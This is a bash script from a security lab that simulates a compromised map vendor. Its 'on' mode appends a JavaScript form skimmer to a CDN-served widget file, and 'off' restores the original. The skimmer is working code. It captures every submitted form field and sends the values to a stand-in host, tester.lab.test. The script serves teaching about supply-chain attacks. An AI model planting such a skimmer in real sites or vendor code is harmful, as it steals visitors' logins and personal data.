#!/usr/bin/env bash
# tamper-cdn.sh: play a compromised map vendor. "on" adds a few lines
# to the Waymark widget that the CDN stand-in serves, as an attacker
# who got into the vendor's build would; "off" puts the real file back.
# Run on your computer (not in Kali) from corvane-lab/lab:
#   ../scripts/ch18/tamper-cdn.sh on      ../scripts/ch18/tamper-cdn.sh off
# LAB ONLY.
set -eu
f=portal-rc2/cdn/waymark/3.2/widget.js
case ${1:-} in
  on)  [ -f $f.orig ] || cp $f $f.orig
       cat $f.orig - > $f <<'JS'
/* Added by the attacker's change to the vendor's build. */
document.addEventListener("submit", (e) => {
  const f = new FormData(e.target);
  new Image().src = "https://tester.lab.test/c?stolen=" +
    encodeURIComponent([...f].map(([k, v]) => k + ":" + v).join(" "));
}, true);
JS
       echo "widget.js tampered: $(wc -c < $f) bytes" ;;
  off) [ -f $f.orig ] && mv $f.orig $f
       echo "widget.js restored: $(wc -c < $f) bytes" ;;
  *)   echo "usage: $0 on|off" >&2; exit 1 ;;
esac
